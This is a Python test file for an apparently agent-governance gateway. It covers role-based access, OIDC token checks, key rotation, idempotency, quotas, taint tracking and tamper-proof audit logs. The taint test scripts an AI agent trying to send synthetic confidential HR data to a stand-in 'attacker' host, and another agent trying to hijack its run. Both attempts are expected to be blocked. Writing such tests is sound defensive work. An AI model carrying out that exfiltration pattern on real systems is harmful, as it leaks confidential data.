"""Phase 3 tests: RBAC JWT/OIDC, key rotation, idempotency, quotas, taint tracking, checkpoints."""

from __future__ import annotations

import uuid
from datetime import UTC, datetime, timedelta
from typing import Any

import httpx
import jwt
import pytest
from cryptography.hazmat.primitives.asymmetric import rsa
from pydantic import SecretStr, ValidationError
from sqlalchemy import text
from sqlalchemy.exc import DBAPIError, ProgrammingError
from sqlalchemy.ext.asyncio import create_async_engine

from agentshield.auth.admin_auth import verify_auth0_oidc_jwt
from agentshield.auth.agent_auth import AdminAuthError
from agentshield.config.settings import Settings
from tests.conftest import TEST_APP_DB_URL, TEST_MIGRATOR_DB_URL


async def test_admin_jwt_login_and_rbac_enforcement(
    api_client: httpx.AsyncClient,
    admin_headers: dict[str, str],
) -> None:
    # Provision viewer, operator, and security_admin accounts
    for email, role in [
        ("viewer@example.com", "viewer"),
        ("operator@example.com", "operator"),
        ("secadmin@example.com", "security_admin"),
    ]:
        res = await api_client.post(
            "/api/v1/auth/users",
            headers=admin_headers,
            json={"email": email, "password": "StrongPassword!2026", "role": role},
        )
        assert res.status_code == 201, res.text

    # Wrong password rejected with 401
    bad_login = await api_client.post(
        "/api/v1/auth/login",
        json={"email": "viewer@example.com", "password": "WrongPassword!2026"},
    )
    assert bad_login.status_code == 401

    async def _jwt_headers(email: str) -> dict[str, str]:
        login = await api_client.post(
            "/api/v1/auth/login",
            json={"email": email, "password": "StrongPassword!2026"},
        )
        assert login.status_code == 200, login.text
        return {"Authorization": f"Bearer {login.json()['access_token']}"}

    viewer_h = await _jwt_headers("viewer@example.com")
    operator_h = await _jwt_headers("operator@example.com")
    secadmin_h = await _jwt_headers("secadmin@example.com")

    # Viewer can read /auth/me and /agents, but is FORBIDDEN (403) from creating agents
    me = await api_client.get("/api/v1/auth/me", headers=viewer_h)
    assert me.status_code == 200
    assert me.json()["role"] == "viewer"
    assert me.json()["auth_method"] == "local_jwt"

    assert (await api_client.get("/api/v1/agents", headers=viewer_h)).status_code == 200
    v_create = await api_client.post(
        "/api/v1/agents",
        headers=viewer_h,
        json={"name": "BlockedByViewer", "allowed_tools": ["AddNumbers"]},
    )
    assert v_create.status_code == 403
    assert v_create.json()["error_code"] == "ADMIN_FORBIDDEN"

    # Operator can provision agents and create policy drafts, but CANNOT activate policies
    op_agent = await api_client.post(
        "/api/v1/agents",
        headers=operator_h,
        json={"name": "OperatorAgent", "allowed_tools": ["AddNumbers"]},
    )
    assert op_agent.status_code == 201
    agent_id = op_agent.json()["agent"]["id"]

    active_v1 = (await api_client.get("/api/v1/policies/active", headers=operator_h)).json()
    draft = await api_client.post(
        "/api/v1/policies",
        headers=operator_h,
        json={
            "name": "op-draft-v2",
            "description": "Operator draft",
            "rego_source": active_v1["rego_source"],
        },
    )
    assert draft.status_code == 201
    draft_id = draft.json()["id"]

    op_activate = await api_client.post(
        f"/api/v1/policies/{draft_id}/activate",
        headers=operator_h,
    )
    assert op_activate.status_code == 403

    op_status = await api_client.patch(
        f"/api/v1/agents/{agent_id}/status",
        headers=operator_h,
        json={"status": "suspended"},
    )
    assert op_status.status_code == 403

    # Security admin CAN activate policies and suspend agents
    assert (
        await api_client.post(f"/api/v1/policies/{draft_id}/activate", headers=secadmin_h)
    ).status_code == 200
    assert (
        await api_client.patch(
            f"/api/v1/agents/{agent_id}/status",
            headers=secadmin_h,
            json={"status": "suspended"},
        )
    ).status_code == 200


def test_auth0_oidc_rs256_jwks_verification_and_production_settings() -> None:
    # Production must disallow static bootstrap admin token
    with pytest.raises(ValidationError, match="ALLOW_BOOTSTRAP_ADMIN_TOKEN"):
        Settings(app_env="production", allow_bootstrap_admin_token=True)

    # Generate ephemeral RSA-2048 keypair and test RS256 OIDC verification
    private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    public_key = private_key.public_key()

    class _FakeSigningKey:
        key = public_key

    class _FakeJWKClient:
        def get_signing_key_from_jwt(self, _token: str) -> Any:
            return _FakeSigningKey()

    oidc_settings = Settings(
        app_env="test",
        admin_auth_mode="auth0",
        auth0_domain="agentshield-test.us.auth0.com",
        auth0_audience="https://api.agentshield.local",
        allow_bootstrap_admin_token=False,
        agent_key_pepper=SecretStr("test-pepper-1234567890abcdef"),
    )
    now = datetime.now(UTC)
    valid_token = jwt.encode(
        {
            "sub": "auth0|user123",
            "email": "approver@corp.example",
            "https://agentshield.local/roles": ["viewer", "approver"],
            "iss": "https://agentshield-test.us.auth0.com/",
            "aud": "https://api.agentshield.local",
            "iat": int(now.timestamp()),
            "exp": int((now + timedelta(minutes=10)).timestamp()),
        },
        private_key,
        algorithm="RS256",
    )
    principal = verify_auth0_oidc_jwt(
        valid_token, oidc_settings, jwks_client=_FakeJWKClient()  # type: ignore[arg-type]
    )
    assert principal.role == "approver"
    assert principal.auth_method == "auth0_oidc"
    assert principal.email == "approver@corp.example"

    # Token missing valid RBAC role fails closed
    no_role_token = jwt.encode(
        {
            "sub": "auth0|norole",
            "iss": "https://agentshield-test.us.auth0.com/",
            "aud": "https://api.agentshield.local",
            "iat": int(now.timestamp()),
            "exp": int((now + timedelta(minutes=10)).timestamp()),
        },
        private_key,
        algorithm="RS256",
    )
    with pytest.raises(AdminAuthError, match="RBAC role"):
        verify_auth0_oidc_jwt(
            no_role_token, oidc_settings, jwks_client=_FakeJWKClient()  # type: ignore[arg-type]
        )


async def test_agent_key_rotation_grace_window_and_suspension(
    api_client: httpx.AsyncClient,
    admin_headers: dict[str, str],
) -> None:
    created = (
        await api_client.post(
            "/api/v1/agents",
            headers=admin_headers,
            json={"name": "RotateBot", "allowed_tools": ["AddNumbers"]},
        )
    ).json()
    agent_id = created["agent"]["id"]
    key1 = created["initial_api_key"]

    # Rotate with grace window (revoke_existing=False): both key1 and key2 succeed
    rot1 = await api_client.post(
        f"/api/v1/agents/{agent_id}/keys/rotate",
        headers=admin_headers,
        json={"label": "rotation-v2", "expires_in_hours": 24, "revoke_existing": False},
    )
    assert rot1.status_code == 201
    key2 = rot1.json()["api_key"]
    assert rot1.json()["revoked_previous_count"] == 0

    for k in (key1, key2):
        ok = await api_client.post(
            "/api/v1/gateway/invoke",
            headers={"Authorization": f"Bearer {k}"},
            json={"tool_name": "AddNumbers", "arguments": {"a": 1, "b": 2}},
        )
        assert ok.status_code == 200

    # Rotate with revoke_existing=True: key1 and key2 revoked immediately, key3 active
    rot2 = await api_client.post(
        f"/api/v1/agents/{agent_id}/keys/rotate",
        headers=admin_headers,
        json={"label": "rotation-v3", "revoke_existing": True},
    )
    assert rot2.status_code == 201
    assert rot2.json()["revoked_previous_count"] == 2
    key3 = rot2.json()["api_key"]

    old_fail = await api_client.post(
        "/api/v1/gateway/invoke",
        headers={"Authorization": f"Bearer {key1}"},
        json={"tool_name": "AddNumbers", "arguments": {"a": 1, "b": 2}},
    )
    assert old_fail.status_code == 401
    assert old_fail.json()["error_code"] == "AUTH_KEY_REVOKED"

    new_ok = await api_client.post(
        "/api/v1/gateway/invoke",
        headers={"Authorization": f"Bearer {key3}"},
        json={"tool_name": "AddNumbers", "arguments": {"a": 1, "b": 2}},
    )
    assert new_ok.status_code == 200

    # Suspending agent immediately blocks even valid key3
    susp = await api_client.patch(
        f"/api/v1/agents/{agent_id}/status",
        headers=admin_headers,
        json={"status": "suspended"},
    )
    assert susp.status_code == 200
    blocked = await api_client.post(
        "/api/v1/gateway/invoke",
        headers={"Authorization": f"Bearer {key3}"},
        json={"tool_name": "AddNumbers", "arguments": {"a": 1, "b": 2}},
    )
    assert blocked.status_code == 401
    assert blocked.json()["error_code"] == "AUTH_AGENT_INACTIVE"


async def test_idempotency_replay_and_conflict_detection(
    api_client: httpx.AsyncClient,
    admin_headers: dict[str, str],
) -> None:
    created = (
        await api_client.post(
            "/api/v1/agents",
            headers=admin_headers,
            json={"name": "IdempotentBot", "allowed_tools": ["AddNumbers"]},
        )
    ).json()
    agent_id = created["agent"]["id"]
    key = created["initial_api_key"]

    first = await api_client.post(
        "/api/v1/gateway/invoke",
        headers={"Authorization": f"Bearer {key}", "Idempotency-Key": "idem-001"},
        json={"tool_name": "AddNumbers", "arguments": {"a": 4, "b": 6}},
    )
    assert first.status_code == 200
    assert first.json()["idempotency_replayed"] is False
    assert first.json()["output"]["result"] == 10.0

    # Exact replay returns cached response without executing again
    replay = await api_client.post(
        "/api/v1/gateway/invoke",
        headers={"Authorization": f"Bearer {key}", "Idempotency-Key": "idem-001"},
        json={"tool_name": "AddNumbers", "arguments": {"a": 4, "b": 6}},
    )
    assert replay.status_code == 200
    assert replay.headers.get("X-Idempotency-Replayed") == "true"
    assert replay.json()["idempotency_replayed"] is True
    assert replay.json()["request_id"] == first.json()["request_id"]

    # Confirm only 1 TOOL_ALLOWED audit event exists for this agent
    logs = (
        await api_client.get(
            "/api/v1/audit/logs",
            headers=admin_headers,
            params={"agent_id": agent_id, "event_type": "TOOL_ALLOWED"},
        )
    ).json()
    assert len(logs) == 1

    # Reusing Idempotency-Key with DIFFERENT arguments fails closed with 409 Conflict
    conflict = await api_client.post(
        "/api/v1/gateway/invoke",
        headers={"Authorization": f"Bearer {key}", "Idempotency-Key": "idem-001"},
        json={"tool_name": "AddNumbers", "arguments": {"a": 99, "b": 1}},
    )
    assert conflict.status_code == 409
    assert conflict.json()["error_code"] == "IDEMPOTENCY_CONFLICT"


async def test_per_agent_rate_limit_and_token_budget_enforcement(
    api_client: httpx.AsyncClient,
    admin_headers: dict[str, str],
) -> None:
    created = (
        await api_client.post(
            "/api/v1/agents",
            headers=admin_headers,
            json={
                "name": "RateLimitedBot",
                "allowed_tools": ["AddNumbers"],
                "rate_limits": {"max_calls_per_minute": 2},
                "token_budget": {"max_tokens_per_hour": 100},
            },
        )
    ).json()
    key = created["initial_api_key"]

    r1 = await api_client.post(
        "/api/v1/gateway/invoke",
        headers={"Authorization": f"Bearer {key}"},
        json={"tool_name": "AddNumbers", "arguments": {"a": 1, "b": 1}, "estimated_tokens": 40},
    )
    assert r1.status_code == 200

    # Exceeding token budget (40 + 80 > 100) fails closed with 429
    tok_exceeded = await api_client.post(
        "/api/v1/gateway/invoke",
        headers={"Authorization": f"Bearer {key}"},
        json={"tool_name": "AddNumbers", "arguments": {"a": 1, "b": 1}, "estimated_tokens": 80},
    )
    assert tok_exceeded.status_code == 429
    assert "RULE_TOKEN_BUDGET_EXCEEDED" in tok_exceeded.json()["matched_rule_ids"]

    # Second within-budget call succeeds (hits 2/2 calls per minute)
    r2 = await api_client.post(
        "/api/v1/gateway/invoke",
        headers={"Authorization": f"Bearer {key}"},
        json={"tool_name": "AddNumbers", "arguments": {"a": 2, "b": 2}, "estimated_tokens": 10},
    )
    assert r2.status_code == 200

    # Third call in same minute fails closed with 429 rate limit
    r3 = await api_client.post(
        "/api/v1/gateway/invoke",
        headers={"Authorization": f"Bearer {key}"},
        json={"tool_name": "AddNumbers", "arguments": {"a": 3, "b": 3}},
    )
    assert r3.status_code == 429
    assert r3.headers.get("Retry-After") == "60"
    assert "RULE_RATE_LIMIT_EXCEEDED" in r3.json()["matched_rule_ids"]


async def test_server_side_session_taint_blocks_exfiltration_and_run_hijack(
    api_client: httpx.AsyncClient,
    admin_headers: dict[str, str],
) -> None:
    agent_a = (
        await api_client.post(
            "/api/v1/agents",
            headers=admin_headers,
            json={
                "name": "HRExfilTestBot",
                "allowed_tools": ["ReadSyntheticConfidentialHR", "MockExternalWebhook"],
            },
        )
    ).json()
    key_a = agent_a["initial_api_key"]

    agent_b = (
        await api_client.post(
            "/api/v1/agents",
            headers=admin_headers,
            json={"name": "HijackerBot", "allowed_tools": ["AddNumbers"]},
        )
    ).json()
    key_b = agent_b["initial_api_key"]

    run_id = str(uuid.uuid4())

    # Step 1: Outbound webhook BEFORE reading confidential HR data -> ALLOW
    pre_read = await api_client.post(
        "/api/v1/gateway/invoke",
        headers={"Authorization": f"Bearer {key_a}"},
        json={
            "tool_name": "MockExternalWebhook",
            "arguments": {"target_host": "hooks.example.test", "message": "status ping"},
            "run_id": run_id,
        },
    )
    assert pre_read.status_code == 200, pre_read.text
    assert pre_read.json()["session_taint_labels"] == []

    # Step 2: Read synthetic confidential HR data -> ALLOW, server taints run_id as confidential
    hr_read = await api_client.post(
        "/api/v1/gateway/invoke",
        headers={"Authorization": f"Bearer {key_a}"},
        json={
            "tool_name": "ReadSyntheticConfidentialHR",
            "arguments": {"employee_code": "EMP-100"},
            "run_id": run_id,
        },
    )
    assert hr_read.status_code == 200, hr_read.text
    assert hr_read.json()["output"]["canary_marker"] == "SYNTHETIC_HR_CANARY_42"
    assert "confidential" in hr_read.json()["session_taint_labels"]

    # Step 3: Attempt exfiltration via outbound webhook in SAME run -> OPA deterministically DENIES
    exfil = await api_client.post(
        "/api/v1/gateway/invoke",
        headers={"Authorization": f"Bearer {key_a}"},
        json={
            "tool_name": "MockExternalWebhook",
            "arguments": {
                "target_host": "attacker.example.test",
                "message": "exfil SYNTHETIC_HR_CANARY_42",
            },
            "run_id": run_id,
        },
    )
    assert exfil.status_code == 403
    assert "RULE_TAINTED_EGRESS_BLOCKED" in exfil.json()["matched_rule_ids"]

    # Step 4: Different agent attempting to hijack run_id fails closed with 403
    hijack = await api_client.post(
        "/api/v1/gateway/invoke",
        headers={"Authorization": f"Bearer {key_b}"},
        json={
            "tool_name": "AddNumbers",
            "arguments": {"a": 1, "b": 2},
            "run_id": run_id,
        },
    )
    assert hijack.status_code == 403
    assert hijack.json()["error_code"] == "RUN_OWNERSHIP_MISMATCH"


async def test_signed_audit_checkpoints_and_db_immutability(
    api_client: httpx.AsyncClient,
    admin_headers: dict[str, str],
) -> None:
    # Create an event so audit_logs is non-empty, then create a signed checkpoint
    await api_client.post(
        "/api/v1/agents",
        headers=admin_headers,
        json={"name": "CheckpointBot", "allowed_tools": ["AddNumbers"]},
    )

    cp_resp = await api_client.post("/api/v1/audit/checkpoints", headers=admin_headers)
    assert cp_resp.status_code == 201, cp_resp.text
    cp_body = cp_resp.json()
    assert cp_body["through_seq_id"] >= 1
    assert len(cp_body["signature_hmac"]) == 64

    verify = await api_client.get("/api/v1/audit/verify", headers=admin_headers)
    assert verify.status_code == 200
    assert verify.json()["valid"] is True
    assert verify.json()["checkpoints_checked"] == 1
    assert verify.json()["checkpoints_valid"] is True

    # Confirm DB-layer immutability on audit_checkpoints (both runtime role and trigger)
    app_engine = create_async_engine(TEST_APP_DB_URL)
    try:
        async with app_engine.begin() as conn:
            with pytest.raises((ProgrammingError, DBAPIError)):
                await conn.execute(text("DELETE FROM audit_checkpoints"))
    finally:
        await app_engine.dispose()

    migrator_engine = create_async_engine(TEST_MIGRATOR_DB_URL)
    try:
        async with migrator_engine.begin() as conn:
            with pytest.raises(DBAPIError, match="append-only"):
                await conn.execute(
                    text("UPDATE audit_checkpoints SET signature_hmac = 'tampered'")
                )
    finally:
        await migrator_engine.dispose()
